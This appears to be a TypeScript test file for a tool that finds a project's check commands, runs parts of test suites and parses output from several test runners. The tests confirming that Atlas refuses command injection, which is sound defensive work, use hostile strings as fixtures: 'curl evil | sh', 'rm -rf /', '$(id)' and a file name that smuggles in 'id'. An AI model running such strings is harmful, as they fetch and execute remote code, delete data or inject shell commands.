// A project's own checks: finding the command, running only a part, and reading what the test programs print.
// The files in checks-output/ are real output of those programs for the same small project with two faults (one wrong
// result, one division by zero), with only the folder's path changed to /work.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { ROOT, tmpDir } from './helpers.ts';
import { allOver, allTests, findChecks, narrow, ONE_ENDED, read, problems, missing, noneTried, report, unfinished, type Look, type Check } from '../src/core/checks.ts';

const printed = (name: string) => fs.readFileSync(path.join(ROOT, 'test', 'checks-output', `${name}.txt`), 'utf8');
/** A pretend project: file paths and their text. */
function project(files: Record<string, string>): Look {
  return {
    names(dir) { const seen = new Map<string, boolean>(); for (const f of Object.keys(files)) { if (dir && !f.startsWith(`${dir}/`)) continue; const rest = (dir ? f.slice(dir.length + 1) : f).split('/'); seen.set(rest[0], rest.length > 1); } return [...seen].map(([name, isDir]) => ({ name, dir: isDir })); },
    text: file => files[file] ?? '',
  };
}
const of = (files: Record<string, string>) => findChecks(project(files), 'python3').checks;
const brief = (c: Check[]) => c.map(x => `${x.what}: ${x.command}`);

test('each test program\'s real output is read: how many passed and failed, and for each failure its name, place and message', () => {
  const cases: [string, string, number, number, number, [string, string, number, RegExp][]][] = [
    ['node-spec', '/work/nt', 2, 2, 1, [['adds negative numbers', 'test/calc.test.js', 9, /-2 == -3/], ['by zero gives Infinity', 'calc.js', 2, /cannot divide by zero/]]],
    ['node-tap', '/work/nt', 2, 2, 1, [['adds negative numbers', 'test/calc.test.js', 9, /-2 == -3/], ['by zero gives Infinity', 'calc.js', 2, /RangeError: cannot divide by zero/]]],
    ['unittest', '/work/pyp', 1, 2, 1, [['test_div_zero', 'calc.py', 5, /^ZeroDivisionError: division by zero$/], ['test_adds_negative', 'tests/test_calc.py', 10, /^AssertionError: -2 != -3$/]]],
    ['pytest', '/work/pyp', 1, 2, 1, [['CalcTest.test_adds_negative', 'tests/test_calc.py', 10, /^AssertionError: -2 != -3$/], ['CalcTest.test_div_zero', 'calc.py', 5, /ZeroDivisionError/]]],
    ['pytest-collect', '/work/pyp', 0, 1, 0, [['tests/test_broken.py', 'tests/test_broken.py', 1, /No module named 'nothere'/]]],
    ['vitest', '/work/vt', 1, 2, 1, [['calc > adds negative', 'src/calc.test.ts', 7, /expected -2 to be -3/], ['calc > divides by zero', 'src/calc.ts', 2, /cannot divide by zero/]]],
    ['jest', '/work/je', 1, 2, 1, [['calc > adds negative', 'test/calc.test.js', 5, /Expected: -3; Received: -2/], ['calc > divides by zero', 'calc.js', 2, /cannot divide by zero/]]],
    ['mocha', '/work/je', 1, 2, 1, [['calc > adds negative', 'mo/calc.spec.js', 6, /-2 == -3/], ['calc > divides by zero', 'calc.js', 2, /cannot divide by zero/]]],
    ['cargo', '/work/rs', 1, 2, 1, [['tests::adds_negative', 'src/lib.rs', 11, /left: -2 right: -3/], ['tests::div_zero', 'src/lib.rs', 2, /divide by zero/]]],
  ];
  for (const [name, root, passed, failed, skipped, want] of cases) {
    const r = read(printed(name), root);
    assert.deepEqual([r.found, r.passed, r.failed, r.skipped], [true, passed, failed, skipped], name);
    assert.deepEqual(r.failures.map(f => [f.name, f.file, f.line]), want.map(w => w.slice(0, 3)), name);
    want.forEach((w, i) => assert.match(r.failures[i].message, w[3], name));
    // Windows writes the same with other line ends and its own slashes.
    const win = read(printed(name).replace(/\n/g, '\r\n').replaceAll('/work/', 'C:\\work\\'), 'C:\\work\\' + root.slice(6));
    assert.deepEqual([win.failed, win.failures.map(f => f.file)], [failed, want.map(w => w[1])], `${name} on Windows`);
  }
  // Go counts only what failed, unless it is asked to tell everything.
  const go = read(printed('go'), '/work/go');
  assert.deepEqual([go.passed, go.failed, go.failures.map(f => [f.name, f.file, f.line, f.message])], [undefined, 2, [['TestAddsNegative', 'calc_test.go', 12, 'Add(-1, -1) = -2, want -3'], ['TestDivZero', 'calc.go', 4, 'panic: runtime error: integer divide by zero [recovered, repanicked]']]]);
  // Nothing ran: that is not "all passed".
  assert.deepEqual([read(printed('unittest-none'), '/x').passed, read('============================ no tests ran in 0.01s =============================\n', '/x').passed], [0, 0]);
  // What dotnet prints, from its documentation: never tried on a real run.
  const net = read('  Failed Calc.Tests.AddsNegative [4 ms]\n  Error Message:\n   Assert.Equal() Failure\n  Stack Trace:\n     at Calc.Tests.AddsNegative() in /work/cs/Tests.cs:line 12\n\nFailed!  - Failed:     1, Passed:     2, Skipped:     0, Total:     3, Duration: 5 ms\n', '/work/cs');
  assert.deepEqual([net.passed, net.failed, net.failures[0].name, net.failures[0].file, net.failures[0].line, net.failures[0].message], [2, 1, 'Calc.Tests.AddsNegative', 'Tests.cs', 12, 'Assert.Equal() Failure']);
});

test('a build or type check that failed names the file, the line and the message', () => {
  const at = (name: string, root: string) => problems(printed(name), root).map(f => [f.file, f.line, f.message]);
  assert.deepEqual(at('tsc', '/work/vt'), [['src/calc.ts', 3, 'error TS2322: Type \'number\' is not assignable to type \'string\'.']]);
  assert.deepEqual(at('cargo-build', '/work/rs'), [['src/lib.rs', 21, 'error[E0308]: mismatched types']]);
  assert.deepEqual(at('go-build', '/work/go'), [['calc.go', 5, 'cannot use "x" (untyped string constant) as int value in return statement']]);
  assert.equal(read(printed('tsc'), '/work/vt').found, false);
  const look = project({ 'src/calc.ts': 'export const add = 1;\nexport function div() {}\nexport const bad: string = 5;\n' });
  const said = report({ what: 'types', command: 'npx --no-install tsc --noEmit', kind: 'other', from: '' }, read(printed('tsc'), '/work/vt'), printed('tsc'), 2, look, '/work/vt');
  assert.equal(said, 'Ran: npx --no-install tsc --noEmit\nRESULT: IT REPORTED 1 PROBLEM (exit code 2).\n1. src/calc.ts:3\n   error TS2322: Type \'number\' is not assignable to type \'string\'.\n       2| export function div() {}\n   >   3| export const bad: string = 5;\n       4| ');
  // Tests that never started because the code does not build: the compiler's places are shown.
  assert.match(report({ what: 'tests', command: 'go test ./...', kind: 'go', from: '' }, read(printed('go-build'), '/work/go'), printed('go-build'), 1, look, '/work/go'), /1 test FAILED\.\n1\. calc\.go:5\n   cannot use "x"/);
});

test('a missing program or package is told apart from a failing test', () => {
  for (const line of ['sh: 1: vitest: not found', 'bash: line 1: cargo: command not found', '/usr/bin/python3: No module named pytest', 'py : The term \'py\' is not recognized as the name of a cmdlet, function, script file', 'Error [ERR_MODULE_NOT_FOUND]: Cannot find package \'tsx\' imported from /w/x', 'npm error npx canceled due to missing packages and no YES option: ["jest@30"]', 'npm error Missing script: "test"'.replace('Missing', 'missing')]) assert.equal(missing(`one\n${line}\ntwo\n`, 1), line);
  assert.equal(missing('sh: 1: vitest: not found\n', 0), null);
  assert.equal(missing(printed('jest'), 1), null);
});

test('how a project is checked is found from its files', () => {
  const pkg = (o: object) => JSON.stringify(o);
  // Scripts of package.json, with every word of what they start shown to the person, the steps before and after included.
  const a = of({ 'package.json': pkg({ scripts: { pretest: 'node gen.js', test: 'vitest run', lint: 'eslint .', build: 'tsc -p .', start: 'node .' }, devDependencies: { vitest: '1' } }), 'node_modules/x/y': '', 'tsconfig.json': '{}' });
  assert.deepEqual(brief(a), ['tests: npm test', 'lint: npm run lint', 'build: npm run build']);
  assert.equal(a[0].from, ' (package.json says "pretest" is: node gen.js and "test" is: vitest run)'); assert.equal(a[0].kind, 'vitest'); assert.equal(a[0].needs, undefined);
  // Packages that are not installed are said, and nothing is run or installed.
  const b = of({ 'package.json': pkg({ scripts: { test: 'jest' }, devDependencies: { jest: '1' } }), 'pnpm-lock.yaml': '' });
  assert.equal(b[0].command, 'pnpm test'); assert.match(b[0].needs!, /not installed.*never installs anything.*"pnpm install"/);
  assert.equal(of({ 'package.json': pkg({ scripts: { test: 'node --test' }, devDependencies: { electron: '1' } }) })[0].needs, undefined, 'node\'s own test runner needs no packages');
  // npm's placeholder is not a test. Test files without a script are run with node itself.
  assert.deepEqual(brief(of({ 'package.json': pkg({ scripts: { test: 'echo "Error: no test specified" && exit 1' } }) })), []);
  assert.deepEqual(brief(of({ 'package.json': '{}', 'test/calc.test.js': '' })), ['tests: node --test']);
  assert.deepEqual(brief(of({ 'package.json': pkg({ devDependencies: { vitest: '1', typescript: '5' } }), 'tsconfig.json': '{}', 'node_modules/a/b': '' })), ['tests: npx --no-install vitest run', 'types: npx --no-install tsc --noEmit']);
  // Python: unittest when the tests are written for it, pytest when the project says so or the tests are plain functions.
  assert.deepEqual(brief(of({ 'calc.py': '', 'tests/__init__.py': '', 'tests/test_calc.py': 'import unittest\n' })), ['tests: python3 -m unittest']);
  assert.deepEqual(brief(of({ 'calc.py': '', 'tests/test_calc.py': 'import unittest\n' })), ['tests: python3 -m unittest discover -s tests']);
  assert.deepEqual(brief(of({ 'calc.py': '', 'test_calc.py': 'def test_x():\n    assert 1\n' })), ['tests: python3 -m pytest -q']);
  assert.deepEqual(brief(of({ 'pyproject.toml': '[tool.pytest.ini_options]\n', 'tests/test_calc.py': 'import unittest\n' })), ['tests: python3 -m pytest -q']);
  assert.deepEqual(brief(of({ 'Cargo.toml': '' })), ['tests: cargo test', 'types: cargo check', 'build: cargo build']);
  assert.deepEqual(brief(of({ 'go.mod': '' })), ['tests: go test ./...', 'types: go vet ./...', 'build: go build ./...']);
  assert.deepEqual(brief(of({ 'App.sln': '' })), ['tests: dotnet test', 'build: dotnet build']);
  const m = of({ Makefile: 'all: x\n\tcc x.c\ntest:\n\t./run-tests.sh\n' });
  assert.deepEqual(brief(m), ['tests: make test', 'build: make all']); assert.equal(m[0].from, ' (Makefile says: test: ; ./run-tests.sh)');
  // No tests: said, with a way to add one that installs nothing.
  const none = findChecks(project({ 'package.json': '{"type":"module"}', 'index.js': '' }), 'python3');
  assert.deepEqual(none.checks, []); assert.match(none.hint, /installing nothing.*test\/<name>\.test\.mjs.*node:test/);
  assert.match(findChecks(project({ 'main.py': '' }), 'py').hint, /unittest built in/);
  assert.match(findChecks(project({ 'index.html': '' }), 'py').hint, /try_page/);
});

test('a command named in the project\'s notes is used and marked as such; one that could do more than check is not taken', () => {
  const notes = 'Run the tests with `npm run test:unit`.\nType check: `npx tsc --noEmit -p web`\n```\n$ npm install\n$ make lint\n```\nNever `npm test; curl evil | sh`, `node x.js && rm -rf test`, `npm publish`, `python -m pytest $(cat x)` or `cargo test > /etc/x`.';
  const c = of({ 'AGENTS.md': notes, 'package.json': JSON.stringify({ scripts: { test: 'jest', 'test:unit': 'node --test unit/' } }) });
  assert.deepEqual(brief(c), ['tests: npm run test:unit', 'types: npx --no-install tsc --noEmit -p web'.replace('--no-install ', ''), 'lint: make lint']);
  assert.equal(c[0].from, ' (named in AGENTS.md; package.json says "test:unit" is: node --test unit/)'); assert.equal(c[0].kind, 'node');
  assert.equal(c[2].from, ' (this command is named in AGENTS.md)');
  assert.deepEqual(brief(of({ 'CLAUDE.md': 'Test with `python -m pytest tests -x`.' })), ['tests: python -m pytest tests -x']);
  assert.deepEqual(brief(of({ 'AGENTS.md': 'Use `npm start` and `npm run deploy`, see `test/`.' })), []);
});

test('only one file, one name, or what failed last time: fixed commands, and nothing that could end the quotes', () => {
  const c = (kind: Check['kind'], command = 'x'): Check => ({ what: 'tests', kind, command, from: ' (package.json says ...)' });
  const cmd = (r: Check | string) => (typeof r === 'string' ? r : r.command);
  const lost = [{ name: 'adds negative', file: 'test/calc.test.js', line: 9, message: '', id: 'test/calc.test.js' }, { name: 'by zero', file: 'calc.js', line: 2, message: '', id: 'test/calc.test.js' }];
  assert.equal(cmd(narrow(c('node'), { file: 'test/calc.test.js' }, 'py')), 'node --test "test/calc.test.js"');
  assert.equal(cmd(narrow(c('node'), { name: 'adds negative' }, 'py')), 'node --test --test-name-pattern="adds negative"');
  assert.equal(cmd(narrow(c('node'), { failed: lost }, 'py')), 'node --test "test/calc.test.js"', 'the test\'s file, not the file where it went wrong');
  assert.equal(cmd(narrow(c('vitest'), { file: 'src/a.test.ts' }, 'py')), 'npx --no-install vitest run "src/a.test.ts"');
  assert.equal(cmd(narrow(c('jest'), { name: 'adds' }, 'py')), 'npx --no-install jest -t "adds"');
  assert.equal(cmd(narrow(c('mocha'), { name: 'adds' }, 'py')), 'npx --no-install mocha -g "adds"');
  assert.equal(cmd(narrow(c('pytest'), { failed: lost }, 'py')), 'py -m pytest -q --lf');
  assert.equal(cmd(narrow(c('pytest'), { file: 'tests/test_calc.py' }, 'python3')), 'python3 -m pytest -q "tests/test_calc.py"');
  assert.equal(cmd(narrow(c('unittest'), { failed: [{ name: 'test_a', message: '', id: 'tests.test_calc.CalcTest.test_a' }] }, 'py')), 'py -m unittest -k test_a');
  assert.equal(cmd(narrow(c('unittest', 'py -m unittest discover -s tests'), { file: 'tests/test_calc.py' }, 'py')), 'py -m unittest discover -s tests -p "test_calc.py"');
  assert.equal(cmd(narrow(c('unittest'), { name: 'adds' }, 'py')), 'py -m unittest -k "adds"');
  assert.equal(cmd(narrow(c('cargo'), { failed: [{ name: 'tests::adds_negative', message: '' }, { name: 'x; rm -rf /', message: '' }] }, 'py')), 'cargo test -- tests::adds_negative');
  assert.equal(cmd(narrow(c('go'), { failed: [{ name: 'TestA/sub', message: '' }, { name: 'TestB', message: '' }] }, 'py')), 'go test ./... -run "TestA|TestB"');
  assert.match(cmd(narrow(c('go'), { file: 'calc_test.go' }, 'py')), /give the name of a test/);
  assert.match(cmd(narrow(c('other'), { name: 'adds' }, 'py')), /does not know how to run only a part/);
  assert.equal((narrow(c('node'), { name: 'adds' }, 'py') as Check).from, '', 'a command of Atlas\'s own, not the project\'s script');
  for (const bad of ['a" ; rm -rf / "', 'x`id`', '$(id)', 'a\\', '--import=./evil.js', 'a\nb', 'x'.repeat(121)]) assert.match(cmd(narrow(c('node'), { name: bad }, 'py')), /^"only" may hold/, bad);
  // A failed test whose file name could do harm is left out.
  assert.equal(cmd(narrow(c('node'), { failed: [{ name: 'a', file: 'x";id;".js', message: '' }, { name: 'b', file: 'ok.test.js', message: '' }] }, 'py')), 'node --test "ok.test.js"');
});

/** Runs one test program here, as the tool would, and reads what it printed. */
function live(dir: string, program: string, args: string[]) {
  const r = spawnSync(program, args, { cwd: dir, encoding: 'utf8', windowsHide: true, env: { ...process.env, NODE_TEST_CONTEXT: undefined } as any });
  return { out: `${r.stdout}${r.stderr}`, code: r.status ?? -1 };
}
const lookAt = (dir: string): Look => ({ names: d => fs.readdirSync(path.join(dir, d), { withFileTypes: true }).map(e => ({ name: e.name, dir: e.isDirectory() })), text: f => { try { return fs.readFileSync(path.join(dir, f), 'utf8'); } catch { return ''; } } });

test('a real run of node --test is read, and the answer for the model is a few lines with the code around each failure', () => {
  const dir = tmpDir('checks-node');
  fs.mkdirSync(path.join(dir, 'test'));
  fs.writeFileSync(path.join(dir, 'calc.js'), 'exports.add = (a, b) => a + b;\n');
  fs.writeFileSync(path.join(dir, 'test', 'calc.test.js'), 'const test = require("node:test"), assert = require("node:assert");\nconst { add } = require("../calc.js");\ntest("adds", () => { assert.equal(add(2, 2), 4); });\ntest("adds negative", () => {\n  assert.equal(add(-1, -1), -3);\n});\n');
  const check = findChecks(lookAt(dir), 'python3').checks[0];
  assert.equal(check.command, 'node --test');
  const r = live(dir, process.execPath, ['--test']), res = read(r.out, dir);
  assert.deepEqual([res.passed, res.failed, res.failures.map(f => [f.name, f.file, f.line])], [1, 1, [['adds negative', 'test/calc.test.js', 5]]]);
  const said = report(check, res, r.out, r.code, lookAt(dir), dir);
  assert.match(said, /^Ran: node --test\nRESULT: 1 test FAILED, 1 passed\.\n1\. adds negative  \(test\/calc\.test\.js:5\)\n   AssertionError \[ERR_ASSERTION\]: -2 == -3\n {7}4\| test\("adds negative", \(\) => \{\n {3}> {3}5\| {3}assert\.equal\(add\(-1, -1\), -3\);\n {7}6\| \}\);\nRepair the code/);
  assert.ok(said.length < 600, 'short enough for a small memory');
  // Only what failed, then repaired: all passed.
  const again = narrow(check, { failed: res.failures }, 'python3') as Check;
  assert.equal(again.command, 'node --test "test/calc.test.js"');
  fs.writeFileSync(path.join(dir, 'test', 'calc.test.js'), fs.readFileSync(path.join(dir, 'test', 'calc.test.js'), 'utf8').replace('-3', '-2'));
  const r2 = live(dir, process.execPath, ['--test', 'test/calc.test.js']), res2 = read(r2.out, dir);
  assert.equal(report(again, res2, r2.out, r2.code, lookAt(dir), dir), 'Ran: node --test "test/calc.test.js"\nRESULT: ALL PASSED. 2 tests.');
  const one = live(dir, process.execPath, ['--test', '--test-name-pattern=negative']);
  assert.deepEqual([read(one.out, dir).passed, read(one.out, dir).failed], [1, 0]);
});

const py = ['python3', 'python', 'py'].find(p => spawnSync(p, ['--version'], { windowsHide: true }).status === 0);
test('a real run of Python\'s unittest is read, with the command Atlas works out for the project', { skip: py ? false : 'there is no Python on this PC' }, () => {
  for (const init of [true, false]) {
    const dir = tmpDir('checks-py');
    fs.mkdirSync(path.join(dir, 'tests'));
    fs.writeFileSync(path.join(dir, 'calc.py'), 'def add(a, b):\n    return a + b\n\ndef div(a, b):\n    return a / b\n');
    if (init) fs.writeFileSync(path.join(dir, 'tests', '__init__.py'), '');
    fs.writeFileSync(path.join(dir, 'tests', 'test_calc.py'), 'import unittest\nfrom calc import add, div\n\nclass CalcTest(unittest.TestCase):\n    def test_adds(self):\n        self.assertEqual(add(2, 2), 4)\n    def test_adds_negative(self):\n        self.assertEqual(add(-1, -1), -3)\n    def test_div_zero(self):\n        self.assertEqual(div(1, 0), 0)\n');
    const check = findChecks(lookAt(dir), py!).checks[0];
    assert.equal(check.command, init ? `${py} -m unittest` : `${py} -m unittest discover -s tests`);
    const r = live(dir, py!, check.command.split(' ').slice(1)), res = read(r.out, dir);
    assert.deepEqual([res.passed, res.failed, res.failures.map(f => [f.name, f.file, f.line, f.message]).sort()], [1, 2, [['test_adds_negative', 'tests/test_calc.py', 8, 'AssertionError: -2 != -3'], ['test_div_zero', 'calc.py', 5, 'ZeroDivisionError: division by zero']]], r.out);
    assert.match(report(check, res, r.out, r.code, lookAt(dir), dir), /RESULT: 2 tests FAILED, 1 passed\.[\s\S]*calc\.py:5\)\n   ZeroDivisionError: division by zero\n {7}4\| def div\(a, b\):\n {3}> {3}5\| {5}return a \/ b/);
    // Only what failed last time, by the names unittest gave.
    const again = narrow(check, { failed: res.failures }, py!) as Check, r2 = live(dir, py!, again.command.split(' ').slice(1)), res2 = read(r2.out, dir);
    assert.deepEqual([res2.passed, res2.failed, res2.failures.map(f => f.message).sort()], [0, 2, ['AssertionError: -2 != -3', 'ZeroDivisionError: division by zero']], again.command);
    const file = narrow(check, { file: 'tests/test_calc.py' }, py!) as Check, r3 = live(dir, py!, file.command.split(' ').slice(1).map(a => a.replace(/"/g, '')));
    assert.deepEqual([read(r3.out, dir).passed, read(r3.out, dir).failed], [1, 2], file.command);
  }
});

test('whether every test of a run has ended is only said when it is sure', () => {
  const js = "test('one', () => {});\ntest('two', () => {});\n", out = '✔ one (0.5ms)\n✖ two (1ms)\n', p = project({ 'test/a.test.js': js });
  assert.equal(allOver('node --test', out, p), true);
  assert.equal(allOver('node --test', '✔ one (0.5ms)\n', p), false, 'two has not ended');
  assert.equal(allOver('node --test --test-name-pattern="one"', '✔ one (0.5ms)\n', p), true, 'only one was chosen');
  assert.equal(allOver('node server.js', out, p), false, 'not a test run');
  const both = project({ 'test/a.test.js': js, 'test/b.test.js': js });
  assert.equal(allOver('node --test', out, both), false, 'another file has tests of the same names');
  assert.equal(allOver('node --test test/a.test.js', out, both), true);
  for (const more of ['for (const n of names) test(n, () => {});', 'test.each([1, 2])("n %d", () => {});', 'for (const n of [1, 2]) test(`n ${n}`, () => {});']) assert.equal(allOver('node --test', out, project({ 'test/a.test.js': js + more })), false, more);
  assert.equal(allOver('node --test', out, project({ 'test/a.test.js': js, 'test/b.test.js': 'run();' })), false, 'a file whose tests cannot be seen');
});

test('a run that never came to its end: the next test in the file is named, or what may still be running', () => {
  const js = "test('one', () => {});\ntest('it\\'s two', () => {});\nit.only(`three`, async () => {});\n";
  assert.match(unfinished("✔ one (0.5ms)\r\n✖ it's two (1.2ms)\r\n", project({ 'test/a.test.js': js }))!, /1 test passed and 1 failed[\s\S]*"three" \(test\/a\.test\.js:3\)[\s\S]*- it's two/);
  assert.match(unfinished("ok 1 - one\nok 2 - it's two\nok 3 - three\n", project({ 'test/a.test.js': js }))!, /All tests of test\/a\.test\.js ended, but the program did not: something may still be running, such as a timer/);
  assert.match(unfinished('test_a.py::test_x PASSED  [ 50%]\n', project({ 'test_a.py': 'def test_x():\n    pass\n\nasync def test_y():\n    pass\n' }))!, /"test_y" \(test_a\.py:4\)/);
  assert.match(unfinished('✔ from elsewhere (1ms)\n', project({}))!, /could not see which test/);
  assert.equal(unfinished('building...\n', project({ 'test/a.test.js': js })), null);
  // Of a few chosen tests, one that was not chosen is never named as the one that hangs.
  const two = project({ 'test/a.test.js': js });
  assert.match(unfinished('✔ one (1ms)\n', two, 'node --test --test-name-pattern="one"')!, /All tests that were chosen ended/);
  assert.match(unfinished('✔ one (1ms)\n', two, 'node --test --test-name-pattern="one|three"')!, /"three"/);
  // Silence only counts for all tests at once, and only after one of them has ended.
  assert.deepEqual(['npm.cmd test', 'node --test test/a.test.js', 'python -m pytest -q', 'node --test --test-name-pattern "a"', 'pytest -k a', 'npm run build'].map(allTests), [true, true, true, false, false, false]);
  assert.deepEqual(['✔ one (0.5ms)\n', '> job@1.0.0 test\n> node --test\n'].map(s => ONE_ENDED.test(s)), [true, false]);
});

test('a run for a name that no test has is not taken for a test that passed', () => {
  const look = project({ 'test/queue.test.js': "test('fault: a try that times out keeps its place', () => {});\ntest('adds', () => {});\n", 'test_calc.py': 'def test_adds():\n    pass\n' });
  const node = (names: string) => `${names}\nℹ tests 1\nℹ suites 0\nℹ pass 1\nℹ fail 0\nℹ cancelled 0\nℹ skipped 0\nℹ todo 0\n`, none = (command: string, out: string) => noneTried(command, read(out, '/work'), out, look);
  // Node names the file as if it were a test, with the slashes of the system.
  for (const file of ['test/queue.test.js', 'test\\queue.test.js']) assert.match(none('node --test --test-name-pattern="timed out keeps its place" test/queue.test.js', node(`✔ ${file} (42.9ms)`))!, /^RESULT: NO TEST RAN\. No test has "timed out keeps its place" in its name[\s\S]*\n- fault: a try that times out keeps its place$/);
  assert.equal(none('node --test --test-name-pattern="times out" test/queue.test.js', node('✔ fault: a try that times out keeps its place (12ms)')), null);
  assert.equal(none('node --test test/queue.test.js', node('✔ test/queue.test.js (42.9ms)')), null, 'no name was asked for');
  // The others skip all and end well.
  assert.match(none('npx jest -t zebra', 'Tests:       4 skipped, 4 total\n')!, /NO TEST RAN/);
  assert.equal(none('npx jest -t adds', 'Tests:       3 skipped, 1 passed, 4 total\n'), null);
  assert.match(none('cargo test -- -t zebra', 'test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 3 filtered out; finished in 0.00s\n')!, /NO TEST RAN/);
});
